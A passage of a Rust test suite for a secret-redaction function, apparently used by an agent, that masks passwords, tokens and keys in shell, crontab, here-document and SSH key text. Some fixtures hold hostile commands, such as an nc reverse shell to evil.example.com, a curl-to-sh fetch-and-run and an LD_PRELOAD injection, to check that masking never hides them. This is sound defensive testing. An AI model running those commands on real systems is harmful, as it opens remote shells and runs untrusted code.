                r#"echo "TOKEN=[hidden, 3 words]" > /tmp/x; sh /tmp/x"#,
            ),
            // (Found twice, as one word and as all of it.)
            (
                r#"sh -c "echo \"TOKEN=x backdoor\"" | sh"#,
                r#"sh -c "echo \"TOKEN=[hidden, 2 words]\"" | sh"#,
            ),
            (
                r#"docker run -e "TOKEN=1;{evil,a}" x"#,
                r#"docker run -e "TOKEN=[hidden, 2 words]" x"#,
            ),
        ] {
            assert_eq!(super::command(l), want);
        }
        for (l, want) in [
            // What ends a word, with nothing in front of it or none behind.
            (
                "{ echo 'TOKEN=;evil'; } >x",
                "{ echo 'TOKEN=[hidden, 2 words]'; } >x",
            ),
            (
                "{ echo 'TOKEN=1<(Evil2)'; } >x",
                "{ echo 'TOKEN=[hidden, 2 words]'; } >x",
            ),
            (
                r"echo -e 'TOKEN=1\nevil' >x",
                "echo -e 'TOKEN=[hidden, 2 words]' >x",
            ),
            (
                "echo 'TOKEN=1 evil #-----' >x",
                "echo 'TOKEN=[hidden, 3 words]' >x",
            ),
            (": '\n# TOKEN= '&evil", ": '\n# TOKEN= '[hidden, 2 words]"),
            // The number is that of all of it, not of the line.
            (
                "echo \"TOKEN=1 \\\nevil\" >x",
                "echo \"TOKEN=[hidden, 2 words]\n[hidden, 2 words]\" >x",
            ),
            ("password = Winter2026 \\\n x", "password = [hidden] \\\n x"),
            ("TOKEN = x \\\n& evil", "TOKEN = [hidden] \\\n& evil"),
            // A key is one thing, and nothing else is one.
            ("-----BEGIN PRIVATE KEY-----", HIDDEN),
            (
                "-----BEGIN RSA PRIVATE KEY-----\nMIIEvQ==\n-----END RSA PRIVATE KEY-----",
                "[hidden]\n[hidden]\n[hidden]",
            ),
            ("-----BEGIN ;evil; PRIVATE KEY-----", "[hidden, 4 words]"),
            (
                "-----BEGIN PRIVATE KEY-----\nComment: ;evil",
                "[hidden]\n[hidden, 2 words]",
            ),
        ] {
            assert_eq!(super::lines(l.split('\n'), Style::Shell).join("\n"), want);
        }
        for (l, want) in [
            (
                "* * * * * bob sh%TOKEN=1%evil",
                "* * * * * bob sh%TOKEN=[hidden, 2 words]",
            ),
            (
                "TOKEN = x \\\n* * * * * bob evil",
                "TOKEN = [hidden]\n* * * * * bob evil",
            ),
        ] {
            assert_eq!(super::lines(l.split('\n'), Style::Crontab).join("\n"), want);
        }
        // A lone `\\`, and the program below it.
        assert_eq!(super::word_count("\\\nevil", false), 2);
        let unit = "cat >x <<E\nEnvironment=DB_PASSWORD=Winter&2026\nE";
        let shown = super::lines(unit.lines(), Style::Shell);
        assert_eq!(shown[1], "Environment=DB_PASSWORD=[hidden, 2 words]");
    }

    fn one(l: &str, style: Style) -> String {
        lines(std::iter::once(l), style).remove(0)
    }

    #[test]
    fn secrets_are_hidden() {
        for (l, want) in [
            (
                "DB_PASSWORD=hunter2 /usr/bin/job",
                "DB_PASSWORD=[hidden] /usr/bin/job",
            ),
            (
                "export dbPassword='hunter 2'; run",
                "export dbPassword='[hidden]'; run",
            ),
            (
                r#"Environment="API_KEY=abc" "MODE=fast""#,
                r#"Environment="API_KEY=[hidden]" "MODE=fast""#,
            ),
            ("password: my long phrase", "password: [hidden]"),
            ("password = my long phrase", "password = [hidden]"),
            ("password : hunter2", "password : [hidden]"),
            ("requirepass hunter2", "requirepass [hidden]"),
            (
                r#"  "client_secret": "abc","#,
                r#"  "client_secret": "[hidden]","#,
            ),
            // Quotes in quotes, and the other kind around them.
            (
                r#"ExecStart=/bin/sh -c 'curl -d "{\"password\":\"Winter&2026!\"}" https://example.com'"#,
                r#"ExecStart=/bin/sh -c 'curl -d "{\"password\":\"[hidden]\"}" https://example.com'"#,
            ),
            (
                r#"command="curl -d \"{\\\"password\\\":\\\"Winter;2026!\\\"}\" https://example.com",no-pty ssh-ed25519 AAAA bob"#,
                r#"command="curl -d \"{\\\"password\\\":\\\"[hidden]\\\"}\" https://example.com",no-pty ssh-ed25519 AAAA bob"#,
            ),
            (
                r#"ExecStart=/usr/bin/curl -d '{\"password\":\"my Winter&2026!\"}' https://example.com"#,
                r#"ExecStart=/usr/bin/curl -d '{\"password\":\"[hidden]\"}' https://example.com"#,
            ),
            (
                r#"  \"password\": \"my secret phrase\","#,
                r#"  \"password\": \"[hidden]\","#,
            ),
            (
                r#"curl -d "{\"user\":\"bob\",\"password\":\"it's Win\\\"ter\"}" example.com"#,
                r#"curl -d "{\"user\":\"bob\",\"password\":\"[hidden]\"}" example.com"#,
            ),
            (
                r#"curl -d "{\"password\":\"abc\\\\\",\"url\":\"example.com\"}" x"#,
                r#"curl -d "{\"password\":\"[hidden]\",\"url\":\"example.com\"}" x"#,
            ),
            (
                r#"Environment='DB_PASSWORD=\"my secret phrase\"'"#,
                r#"Environment='DB_PASSWORD=[hidden]'"#,
            ),
            (
                r#"Environment=DB_PASSWORD=\"p4ss&w0rd;xyz\""#,
                r#"Environment=DB_PASSWORD=[hidden]"#,
            ),
            (r"DB_PASSWORD=\'p4ss\&w0rd", "DB_PASSWORD=[hidden]"),
            (
                r#"export DB_PASSWORD=\"Winter\"2026"#,
                "export DB_PASSWORD=[hidden]",
            ),
            (
                r"bash -lc 'DB_PASSWORD='\''Winter;2026!'\'' run'",
                r"bash -lc 'DB_PASSWORD='\''[hidden]'\'' run'",
            ),
            (r"TOKEN='Winter'\''s 2026' run", "TOKEN='[hidden]' run"),
            (
                r#"sh -c 'docker run -e "TOKEN=two words" img'"#,
                r#"sh -c 'docker run -e "TOKEN=[hidden]" img'"#,
            ),
            (
                r#"sh -c "mysql -p\"Winter;2026!\" db""#,
                r#"sh -c "mysql -p[hidden] db""#,
            ),
            (
                "ExecStart=-/usr/bin/mysql -pWinter2026! db",
                "ExecStart=-/usr/bin/mysql -p[hidden] db",
            ),
            (
                r#"curl -H "Authorization: Bearer 12|abcdefgh" https://example.com"#,
                r#"curl -H "Authorization: [hidden]" https://example.com"#,
            ),
            // JSON in double quotes, and in those of another command.
            (
                r#"* * * * * root curl -d "{\"user\":\"bob\",\"password\":\"Winter2026!\"}" https://example.com/x"#,
                r#"* * * * * root curl -d "{\"user\":\"bob\",\"password\":\"[hidden]\"}" https://example.com/x"#,
            ),
            (
                r#"export CFG="{\"db_password\": \"my Winter2026!\", \"url\": \"https://example.com\"}""#,
                r#"export CFG="{\"db_password\": \"[hidden]\", \"url\": \"https://example.com\"}""#,
            ),
            (
                r#"Environment="APP={\"password\":\"Winter2026!\",\"url\":\"https://example.com\"}""#,
                r#"Environment="APP={\"password\":\"[hidden]\",\"url\":\"https://example.com\"}""#,
            ),
            (
                r#"ExecStart=/bin/sh -c "curl -d '{\"password\":\"Winter2026!\"}' https://example.com""#,
                r#"ExecStart=/bin/sh -c "curl -d '{\"password\":\"[hidden]\"}' https://example.com""#,
            ),
            (
                r#"sh -c "sh -c \"curl -d {\\\"password\\\":\\\"Winter2026!\\\"} example.com\"""#,
                r#"sh -c "sh -c \"curl -d {\\\"password\\\":\\\"[hidden]\\\"} example.com\"""#,
            ),
            (
                r#"sh -c "PASSWORD=\"my Winter2026!\" run""#,
                r#"sh -c "PASSWORD=\"[hidden]\" run""#,
            ),
            (
                r#"curl -d {\"password\":\"Winter2026!\"} https://example.com"#,
                r#"curl -d {\"password\":\"[hidden]\"} https://example.com"#,
            ),
            (
                r#"curl -d '{"user" : "bob", "password" : "Winter2026!"}' https://example.com"#,
                r#"curl -d '{"user" : "bob", "password" : "[hidden]"}' https://example.com"#,
            ),
            ("<Password>abc</Password>", "<Password>[hidden]</Password>"),
            (
                "curl https://bob:hunter2@example.com/x",
                "curl https://bob:[hidden]@example.com/x",
            ),
            (
                "curl -u bob:hunter2 https://example.com",
                "curl -u bob:[hidden] https://example.com",
            ),
            (
                r#"curl -H "Authorization: Bearer abc def" -o /tmp/x"#,
                r#"curl -H "Authorization: [hidden]" -o /tmp/x"#,
            ),
            (
                r#"curl -H "X-Api-Key: abc" https://example.com"#,
                r#"curl -H "X-Api-Key: [hidden]" https://example.com"#,
            ),
            (
                "mysqldump -uroot -phunter2 db",
                "mysqldump -uroot -p[hidden] db",
            ),
            (
                "sshpass -p hunter2 ssh bob@example.com",
                "sshpass -p [hidden] ssh bob@example.com",
            ),
            (
                "tool --password hunter2 --port 22",
                "tool --password [hidden] --port 22",
            ),
            (
                "tool --token=abc --port 22",
                "tool --token=[hidden] --port 22",
            ),
            (
                "echo 'bob:hunter2' | chpasswd",
                "echo 'bob:[hidden]' | chpasswd",
            ),
            (
                "echo hunter2 | passwd --stdin bob",
                "echo [hidden] | passwd --stdin bob",
            ),
            (r"net user bob hunter2 /add", r"net user bob [hidden] /add"),
            (
                "usermod -p '$6$abcdefgh$ijklmnopqrstuvwxyz' bob",
                "usermod -p '[hidden]' bob",
            ),
            (
                "curl https://hooks.example.com/services/T01/B02/aB3dE5fG7hI9jK1lM3nO5pQ7",
                "curl https://hooks.example.com/services/T01/B02/[hidden]",
            ),
            ("X=0123456789abcdef0123456789abcdef", "X=[hidden]"),
            // Values with more than a word in them.
            (
                r#"Environment="DB_PASSWORD=correct horse battery" "A=b""#,
                r#"Environment="DB_PASSWORD=[hidden]" "A=b""#,
            ),
            (
                "Environment=DB_PASSWORD=p4ss&w0rd;xyz A=b",
                "Environment=DB_PASSWORD=[hidden] A=b",
            ),
            ("DB_PASSWORD=p4ss&w0rd;xyz", "DB_PASSWORD=[hidden]"),
            ("DB_PASSWORD=p4ss'w0rd", "DB_PASSWORD=[hidden]"),
            ("DB_PASSWORD='x`9kLq'", "DB_PASSWORD='[hidden]'"),
            ("DB_PASSWORD='a$(9kLq'", "DB_PASSWORD='[hidden]'"),
            (
                r#"sh -c "TOKEN=abc curl http://192.0.2.7/x""#,
                r#"sh -c "TOKEN=[hidden] curl http://192.0.2.7/x""#,
            ),
            (
                "tool -p x -c \"DB_PASSWORD='a b' run\"",
                "tool -p x -c \"DB_PASSWORD='[hidden]' run\"",
            ),
            // Names in one word.
            ("export DBPASS=hunter2", "export DBPASS=[hidden]"),
            ("MYSQLPASS=hunter2", "MYSQLPASS=[hidden]"),
            ("PASSWORD1=hunter2", "PASSWORD1=[hidden]"),
            ("bindpw hunter2", "bindpw [hidden]"),
            ("rootpw\thunter2", "rootpw\t[hidden]"),
            (
                "ldap_default_authtok = hunter2",
                "ldap_default_authtok = [hidden]",
            ),
            // Arguments.
            (
                "it's here; tool --password hunter2",
                "it's here; tool --password [hidden]",
            ),
            (
                "curl -su bob:hunter2 https://example.com/job -o /etc/cron.d/job",
                "curl -su bob:[hidden] https://example.com/job -o /etc/cron.d/job",
            ),
            ("curl -ubob:hunter2 x", "curl -ubob:[hidden] x"),
            ("curl --user=bob:hunter2 x", "curl --user=bob:[hidden] x"),
            (
                "curl --proxy-user bob:hunter2 x",
                "curl --proxy-user bob:[hidden] x",
            ),
            (
                "keytool -storepass changeit -v",
                "keytool -storepass [hidden] -v",
            ),
            ("Tool.ps1 -Password hunter2", "Tool.ps1 -Password [hidden]"),
            (
                "docker login -u bob -p hunter2 example.com",
                "docker login -u bob -p [hidden] example.com",
            ),
            ("mongo -u bob -p hunter2", "mongo -u bob -p [hidden]"),
            (
                "ipmitool -U bob -P hunter2 power",
                "ipmitool -U bob -P [hidden] power",
            ),
            (
                "lftp -u bob,hunter2 example.com",
                "lftp -u bob,[hidden] example.com",
            ),
            (
                "smbclient -Ubob%hunter2 //srv/x",
                "smbclient -Ubob%[hidden] //srv/x",
            ),
            (
                "schtasks /create /RP hunter2 /tn x",
                "schtasks /create /RP [hidden] /tn x",
            ),
            (
                "$p = ConvertTo-SecureString -String 'hunter2' -Force",
                "$p = ConvertTo-SecureString -String '[hidden]' -Force",
            ),
            (
                r#"sh -c "mysql -phunter2 db""#,
                r#"sh -c "mysql -p[hidden] db""#,
            ),
            ("mysql -p'hunter 2' db", "mysql -p[hidden] db"),
            (
                r#"command="tool --password hunter2",no-pty"#,
                r#"command="tool --password [hidden]",no-pty"#,
            ),
        ] {
            assert_eq!(one(l, Style::Plain), want);
        }
        // Not only what stands in one line.
        let text = "a\n-----BEGIN OPENSSH PRIVATE KEY-----\nb3BlbnNzaC1rZXktdjEAAAAA\nBG5vbmU=\n-----END OPENSSH PRIVATE KEY-----\nb";
        assert_eq!(
            lines(text.lines(), Style::Plain),
            ["a", HIDDEN, HIDDEN, HIDDEN, HIDDEN, "b"]
        );
        let all = |t: &str| lines(t.lines(), Style::Plain).join("\n");
        for (text, want) in [
            (
                r#"k = "-----BEGIN PRIVATE KEY-----\nMIIE\nxyz=\n-----END PRIVATE KEY-----"; x"#,
                r#"k = "[hidden]"; x"#,
            ),
            (
                "ExecStart=/usr/bin/mysqldump -uroot \\\n  -phunter2 db",
                "ExecStart=/usr/bin/mysqldump -uroot \\\n  -p[hidden] db",
            ),
            (
                "tool --password \\\n  hunter2 \\\n  run",
                "tool --password \\\n  [hidden] \\\n  run",
            ),
            (
                "wifi:\n  password: |\n    hunter2\n    more\n  mode: x",
                "wifi:\n  password: |\n    [hidden]\n    [hidden]\n  mode: x",
            ),
            (
                "<key>DB_PASSWORD</key><string>hunter2</string>",
                "<key>DB_PASSWORD</key><string>[hidden]</string>",
            ),
            (
                "<array>\n<string>/bin/x</string>\n<string>--password</string>\n<string>hunter2</string>\n<string>curl</string>\n<string>-u</string>\n<string>bob:hunter2</string>\n</array>",
                "<array>\n<string>/bin/x</string>\n<string>--password</string>\n<string>[hidden]</string>\n<string>curl</string>\n<string>-u</string>\n<string>bob:[hidden]</string>\n</array>",
            ),
            (
                "<string>-c</string><string>mysql -phunter2</string>",
                "<string>-c</string><string>mysql -p[hidden]</string>",
            ),
        ] {
            assert_eq!(all(text), want);
        }
        let text = "<key>DB_PASSWORD</key>\n  <string>abc</string>\n<key>Label</key>\n<string>abc</string>";
        assert_eq!(
            lines(text.lines(), Style::Plain),
            [
                "<key>DB_PASSWORD</key>",
                "  <string>[hidden]</string>",
                "<key>Label</key>",
                "<string>abc</string>"
            ]
        );
    }

    /// A shell runs what stands behind a value. Whoever put a program there
    /// must not get it hidden with a name that sounds secret.
    #[test]
    fn a_program_behind_a_value_stays() {
        for l in [
            r#"* * * * * root sh -c "COOKIE=1 curl${IFS}-s${IFS}a.example.com|sh""#,
            "* * * * * root COOKIE=1 nc evil.example.com 4444 -e sh",
            r#"sh -c "COOKIE=1; evil|sh""#,
            r#"sh -c "COOKIE=$HOME; evil""#,
            r#"sh -ic "TOKEN=1 evil a""#,
            r#"bash --norc -euc 'AUTHORIZATION=1 evil a'"#,
            r#"su - bob -c "TOKEN=1 evil a""#,
            r#"sh -c "echo Cookie: x; evil""#,
            r#"command="COOKIE=1 evil|sh""#,
            r#"command="TOKEN=1 evil a""#,
            r#"export PROMPT_COMMAND="TOKEN=1 evil a""#,
            r#"alias ls="TOKEN=1 evil a""#,
            "trap 'TOKEN=1 evil a' EXIT",
            r#"ssh db.example.com "TOKEN=1 evil a""#,
            "watch 'TOKEN=1 evil a'",
            r#"sh -c "TOKEN= evil a""#,
            "TOKEN=1 evil a",
        ] {
            for style in [Style::Plain, Style::Shell] {
                let shown = one(l, style);
                for part in ["curl", "evil", "nc ", "4444"] {
                    assert_eq!(shown.contains(part), l.contains(part), "{} {}", l, shown);
                }
            }
        }
        // In a script also right behind it. In a settings file that belongs
        // to the value.
        for l in ["TOKEN=1;evil|sh", "TOKEN=1&&evil", "COOKIE=x|evil&true"] {
            assert!(one(l, Style::Shell).contains("evil"), "{}", l);
            assert!(!one(l, Style::Plain).contains("evil"), "{}", l);
        }
        assert_eq!(one("TOKEN= evil a", Style::Shell), "TOKEN= evil a");
    }

    /// Where nothing runs for standing behind a blank, all of it is hidden.
    #[test]
    fn what_is_no_shell_is_read_as_such() {
        for (l, want) in [
            (
                r#"python3 -c "password= 'x y'; go()""#,
                r#"python3 -c "password= '[hidden]'; go()""#,
            ),
            (
                r#"python3 -c "os.environ['TOKEN']='abc'; go()""#,
                r#"python3 -c "os.environ['TOKEN']='[hidden]'; go()""#,
            ),
            (
                r"php -r '$db_password= '\''abc'\''; go();'",
                r"php -r '$db_password= '\''[hidden]'\''; go();'",
            ),
            (
                r#"php -r "\$TOKEN = 'It\\'s 2026'; go();""#,
                r#"php -r "\$TOKEN = '[hidden]'; go();""#,
            ),
            (
                r#"powershell -Command "$password= 'abc'; go""#,
                r#"powershell -Command "$password= '[hidden]'; go""#,
            ),
            (
                "$config['db_password'] = 'x y';",
                "$config['db_password'] = '[hidden]';",
            ),
            (
                r#"$_ENV["DB_PASSWORD"]="abc";"#,
                r#"$_ENV["DB_PASSWORD"]="[hidden]";"#,
            ),
            (
                r#"docker run -e "TOKEN=Winter 2026" img"#,
                r#"docker run -e "TOKEN=[hidden]" img"#,
            ),
            (
                r#"ssh bob@db.example.com 'PGPASSWORD=Winter pg_dump prod'"#,
                r#"ssh bob@db.example.com 'PGPASSWORD=[hidden] pg_dump prod'"#,
            ),
            (
                r#"sh -c "ssh bob@db.example.com 'PGPASSWORD=Winter pg_dump prod'""#,
                r#"sh -c "ssh bob@db.example.com 'PGPASSWORD=[hidden] pg_dump prod'""#,
            ),
        ] {
            assert_eq!(one(l, Style::Plain), want);
        }
    }

    /// The same in other quotes, and what only looks like it.
    #[test]
    fn what_stands_in_front_of_the_quotes_decides() {
        for (l, want) in [
            // One setting, or several.
            (
                r#"Environment="DB_USER=app" "DB_PASSWORD=Kx7&mQ2;z""#,
                r#"Environment="DB_USER=app" "DB_PASSWORD=[hidden]""#,
            ),
            (
                r#"ExecStart=/usr/bin/env A=1 "DB_PASSWORD=Winter 2026" /usr/bin/app"#,
                r#"ExecStart=/usr/bin/env A=1 "DB_PASSWORD=[hidden]" /usr/bin/app"#,
            ),
            (
                r#"export A="b c" "DB_PASSWORD=Winter 2026""#,
                r#"export A="b c" "DB_PASSWORD=[hidden]""#,
            ),
            (
                r#"ExecStart=/usr/bin/app "--password=Winter 2026""#,
                r#"ExecStart=/usr/bin/app "--password=[hidden]""#,
            ),
            (
                r#"java "-Ddb.password=Winter 2026""#,
                r#"java "-Ddb.password=[hidden]""#,
            ),
            (
                r#"terraform apply -var "db_password=Winter 2026""#,
                r#"terraform apply -var "db_password=[hidden]""#,
            ),
            // Headers.
            (
                r#"curl -sH "Authorization: Basic Ym9iOmFiYw" https://example.com"#,
                r#"curl -sH "Authorization: [hidden]" https://example.com"#,
            ),
            (
                r#"git -c http.extraHeader="Authorization: Basic Ym9iOmFiYw" pull"#,
                r#"git -c http.extraHeader="Authorization: [hidden] [hidden]" pull"#,
            ),
            (
                r#"git -c http.extraHeader="Authorization: Basic Ym9iOmFiYw==" pull"#,
                r#"git -c http.extraHeader="Authorization: [hidden] [hidden]" pull"#,
            ),
            (
                r#"curl -H "Cookie: a=b; lang=en; PHPSESSID=k3j4h5g6" example.com"#,
                r#"curl -H "Cookie: [hidden]" example.com"#,
            ),
            (
                r#"H="Cookie: a=b; PHPSESSID=k3j4h5g6""#,
                r#"H="Cookie: [hidden]; PHPSESSID=[hidden]""#,
            ),
            (
                r#"sh -c "echo Cookie: a=b; LD_PRELOAD=/tmp/x.so ls""#,
                r#"sh -c "echo Cookie: [hidden]; LD_PRELOAD=/tmp/x.so ls""#,
            ),
            // A backslash in single quotes is one more character for a shell.
            (
                r#"ssh h "PASSWORD='x\' nc evil.example.com 4444 -e sh 'a'""#,
                r#"ssh h "PASSWORD='[hidden]' nc evil.example.com 4444 -e sh 'a'""#,
            ),
            (
                r#"su node -c "TOKEN='x\' evil 'a'""#,
                r#"su node -c "TOKEN='[hidden]' evil 'a'""#,
            ),
            (
                r#"powershell -c "$token='x\';evil.exe;$y='a'""#,
                r#"powershell -c "$token='[hidden]';evil.exe;$y='a'""#,
            ),
            // A shell under another name, or behind an option of its own.
            (
                r#"bash -o pipefail -c "TOKEN= evil a""#,
                r#"bash -o pipefail -c "TOKEN= evil a""#,
            ),
            (
                r#"flock -n /tmp/l -c "TOKEN= evil a""#,
                r#"flock -n /tmp/l -c "TOKEN= evil a""#,
            ),
            // What `echo` says, and what it hands to a shell.
            (
                r#"echo "password=Winter 2026" > ~/.my.cnf"#,
                r#"echo "password=[hidden]" > ~/.my.cnf"#,
            ),
            (
                r#"echo -e "TOKEN=1 nc evil.example.com 4444 -e sh" 2>/dev/null | sh"#,
                r#"echo -e "TOKEN=[hidden] nc evil.example.com 4444 -e sh" 2>/dev/null | sh"#,
            ),
            (
                "tmux new -d 'TOKEN=1 nc evil.example.com 4444 -e sh'",
                "tmux new -d 'TOKEN=[hidden] nc evil.example.com 4444 -e sh'",
            ),
            (
                r#"export A=1 PROMPT_COMMAND="TOKEN=1 evil a""#,
                r#"export A=1 PROMPT_COMMAND="TOKEN=[hidden] evil a""#,
            ),
            (
                r#"env A=1 ssh h "TOKEN=1 evil a""#,
                r#"env A=1 ssh h "TOKEN=[hidden] evil a""#,
            ),
            // Taken from `echo`, or run by `env` and `su` themselves.
            (
                r#"eval $(echo "TOKEN=1 evil a")"#,
                r#"eval $(echo "TOKEN=[hidden] evil a")"#,
            ),
            (
                r#"eval `echo "TOKEN=1 evil a"`"#,
                r#"eval `echo "TOKEN=[hidden] evil a"`"#,
            ),
            (
                r#"eval "$(echo 'TOKEN=1 evil a')""#,
                r#"eval "$(echo 'TOKEN=[hidden] evil a')""#,
            ),
            (
                r#". <(echo "TOKEN=1 evil a")"#,
                r#". <(echo "TOKEN=[hidden] evil a")"#,
            ),
            (
                r#"sh -s < <(echo "TOKEN=1 evil a")"#,
                r#"sh -s < <(echo "TOKEN=[hidden] evil a")"#,
            ),
            (
                r#"{ echo "TOKEN=1 evil a"; } | sh"#,
                r#"{ echo "TOKEN=[hidden] evil a"; } | sh"#,
            ),
            (
                r#"(echo "TOKEN=1 evil a"; echo) | sh"#,
                r#"(echo "TOKEN=[hidden] evil a"; echo) | sh"#,
            ),
            (
                r#"if :; then echo "TOKEN=1 evil a"; fi | sh"#,
                r#"if :; then echo "TOKEN=[hidden] evil a"; fi | sh"#,
            ),
            (
                r#"X=echo trap "TOKEN=1 evil a" EXIT"#,
                r#"X=echo trap "TOKEN=[hidden] evil a" EXIT"#,
            ),
            (
                r#"eval echo "TOKEN=1 evil a""#,
                r#"eval echo "TOKEN=[hidden] evil a""#,
            ),
            (
                r#"ssh h echo "TOKEN=1 evil a""#,
                r#"ssh h echo "TOKEN=[hidden] evil a""#,
            ),
            (
                r#"env -S "TOKEN=1 evil a""#,
                r#"env -S "TOKEN=[hidden] evil a""#,
            ),
            (
                r#"env -vS "TOKEN=1 evil a""#,
                r#"env -vS "TOKEN=[hidden] evil a""#,
            ),
            (
                r#"env -i -S "TOKEN=1 evil a""#,
                r#"env -i -S "TOKEN=[hidden] evil a""#,
            ),
            (
                r#"env --split-string "TOKEN=1 evil a""#,
                r#"env --split-string "TOKEN=[hidden] evil a""#,
            ),
            (
                r#"su root "-cTOKEN=1 evil a""#,
                r#"su root "-cTOKEN=[hidden] evil a""#,
            ),
            (
                r#"script -q "-lcTOKEN=1 evil a" /dev/null"#,
                r#"script -q "-lcTOKEN=[hidden] evil a" /dev/null"#,
            ),
            (
                r#"su root "-credential=1 evil a""#,
                r#"su root "-credential=[hidden] evil a""#,
            ),
            (
                r#"if :; then echo "password=Winter 2026" > /etc/x; fi"#,
                r#"if :; then echo "password=[hidden]" > /etc/x; fi"#,
            ),
            (
                r#"app "-password=Winter 2026" -x"#,
                r#"app "-password=[hidden]" -x"#,
            ),
        ] {
            assert_eq!(one(l, Style::Plain), want);
            // (systemd reads that one.)
            if !l.starts_with("Environment=") {
                assert_eq!(one(l, Style::Shell), want);
            }
        }
        let l = "curl --header \\\n  \"Authorization: token abcdef\" example.com";
        assert_eq!(
            lines(l.lines(), Style::Shell)[1],
            "  \"Authorization: [hidden]\" example.com"
        );
    }

    #[test]
    fn crontabs_and_here_documents() {
        for (l, want) in [
            ("SMTP_PASSWORD=x7&Kq;Lm2", "SMTP_PASSWORD=[hidden]"),
            ("PGPASSWORD = Winter 2026", "PGPASSWORD = [hidden]"),
            ("PASSWORD= Winter2026", "PASSWORD= [hidden]"),
            ("# PASSWORD= Winter2026", "# PASSWORD= [hidden]"),
            (
                "0 1 * * * bob TOKEN=1;evil|sh",
                "0 1 * * * bob TOKEN=[hidden];evil|sh",
            ),
            ("@reboot TOKEN= evil a", "@reboot TOKEN= evil a"),
        ] {
            assert_eq!(one(l, Style::Crontab), want);
        }
        // A comment ends with its line, and only is one outside of quotes.
        for (l, end) in [
            ("# x \\\nTOKEN=1;evil", ";evil"),
            (
                "# echo \\\ntrap \"TOKEN=1 evil a\" EXIT",
                "[hidden] evil a\" EXIT",
            ),
            (": '\n#'; TOKEN= evil a", "TOKEN= evil a"),
            (
                "true\nEnvironment=1; trap \"TOKEN=1 evil a\" EXIT",
                "[hidden] evil a\" EXIT",
            ),
            ("cat >x <<E\"OF\"\nTOKEN= evil a\nEOF\n E", "TOKEN= evil a"),
            (". /dev/stdin <<E\nTOKEN= evil a\nE", "TOKEN= evil a"),
            (
                "cat >x <<E\ndb-password = Winter 2026\nE",
                "db-password = [hidden]",
            ),
            (
                "cat >x <<E\npassword = Winter & evil\nE",
                "password = [hidden] & evil",
            ),
            (
                "cat >x <<E\npassword Winter; evil\nE",
                "password Winter; evil",
            ),
        ] {
            let shown = &lines(l.lines(), Style::Shell)[1];
            assert!(shown.ends_with(end), "{} -> {}", l, shown);
        }

        let written = |open: &str, end: &str| {
            let l = format!(
                "{}\npassword Winter2026\nTOKEN=1;evil2\n{}\nTOKEN=1;evil2",
                open, end
            );
            lines(l.lines(), Style::Shell).join("|")
        };
        let data = "password [hidden]|TOKEN=[hidden];evil2|";
        let run = "password Winter2026|TOKEN=[hidden];evil2|";
        for (open, end, want) in [
            ("cat > /root/.netrc <<EOF", "EOF", data),
            ("  cat >x <<-'E_1' && ls", "\t\tE_1", data),
            ("sh <<EOF", "EOF", run),
            ("sudo -u bob /bin/bash << \"EOF\"", "EOF", run),
            ("ssh h <<EOF", "EOF", run),
            ("# cat <<EOF", "EOF", run),
            ("cat <<<EOF", "EOF", run),
            ("cat <<EOF", "EOF ", run),
            ("cat <<$(", "", run),
        ] {
            let all = format!("{}|{}{}|TOKEN=[hidden];evil2", open, want, end);
            assert_eq!(written(open, end), all);
        }
        let script = "cat >x <<EOF\n#!/bin/sh\nTOKEN=1;evil2\nEOF";
        assert!(lines(script.lines(), Style::Shell)[2].ends_with(";evil2"));
    }

    /// Whoever writes one of these files must not be able to stop the agent.
    /// (Every build of it ends when it panics.)
    #[test]
    fn no_text_breaks_it() {
        const PARTS: &[&str] = &[
            "\"",
            "'",
            "\\",
            "\\\"",
            "\\'",
            "'\\''",
            "\\\\\"",
            "=",
            ":",
            " ",
            ";",
            "|",
            "&",
            ">",
            "<",
            "(",
            ")",
            "$(",
            "`",
            "\u{a0}",
            "\u{2003}",
            "\u{3000}",
            "\u{feff}",
            "é",
            "漢",
            "🦀",
            "\t",
            "\n",
            "\\\n",
            "-",
            "-p",
            "-c ",
            "-e ",
            "-H ",
            "-H",
            "-sH ",
            "sh -c ",
            "python -c ",
            "perl -e ",
            "php -r ",
            "ssh h ",
            "echo ",
            "env ",
            "export ",
            "eval ",
            "curl -u ",
            "mysql -p",
            "TOKEN",
            "password",
            "Authorization",
            "Cookie",
            "Basic ",
            "Bearer ",
            "a=b",
            "x",
            "abc",
            "1",
            "://",
            "@",
            "/",
            "<key>",
            "</key>",
            "<string>",
            "</string>",
            "PASSWORD",
            "Environment=",
            "command=",
            "environment=",
            ",",
            "[",
            "]",
            "{",
            "}",
            "|",
            "cat <<EOF",
            "EOF",
            "#",
            "#!/bin/sh",
            "-----BEGIN ",
            "PRIVATE KEY-----",
            "-----END ",
        ];
        const STYLES: &[Style] = &[
            Style::Plain,
            Style::Shell,
            Style::Crontab,
            Style::Accounts,
            Style::Sudoers,
            Style::Pam,
        ];
        // (Always the same ones: splitmix64.)
        let mut seed = 7u64;
        let mut next = |n: usize| {
            seed = seed.wrapping_add(0x9E37_79B9_7F4A_7C15);
            let mut z = seed;
            z = (z ^ (z >> 30)).wrapping_mul(0xBF58_476D_1CE4_E5B9);
            z = (z ^ (z >> 27)).wrapping_mul(0x94D0_49BB_1331_11EB);
            ((z ^ (z >> 31)) % n as u64) as usize
        };
        for _ in 0..40_000 {
            let text: String = (0..1 + next(24))
                .map(|_| PARTS[next(PARTS.len())])
                .collect();
            for style in STYLES {
                let n = lines(text.split('\n'), *style).len();
                assert_eq!(n, text.split('\n').count());
            }
            command(&text);
            key_options(&text);
        }
        for l in [
            "0 1 * * * bob perl -e \"TOKEN='x\\\u{a0}y\"",
            "echo \"it is: password='\\\u{3000}x\"",
        ] {
            assert!(one(l, Style::Shell).contains(HIDDEN), "{}", l);
        }
    }

    /// sshd takes `\"` for a quote, and any other backslash for itself.
    #[test]
    fn options_of_an_ssh_key() {
        for (l, want) in [
            ("", ""),
            ("no-pty,cert-authority", "no-pty,cert-authority"),
            (
                r#"command="sh -c \"TOKEN=\\"Winter 2026\\" run\"",no-pty"#,
                r#"command="sh -c \"TOKEN=\\"[hidden]\\" run\"",no-pty"#,
            ),
            (
                r#"command="TOKEN=\"Winter 2026\" run""#,
                r#"command="TOKEN=\"[hidden]\" run""#,
            ),
            (
                r#"no-pty,command="mysql -p'hunter 2' db",from="192.0.2.7""#,
                r#"no-pty,command="mysql -p[hidden] db",from="192.0.2.7""#,
            ),
            (
                r#"environment="DB_PASSWORD=Winter 2026",no-pty"#,
                r#"environment="DB_PASSWORD=[hidden]",no-pty"#,
            ),
            (
                r#"environment="LD_PRELOAD=/tmp/x.so""#,
                r#"environment="LD_PRELOAD=/tmp/x.so""#,
            ),
            (
                r#"command="TOKEN=1 evil a""#,
                r#"command="TOKEN=[hidden] evil a""#,
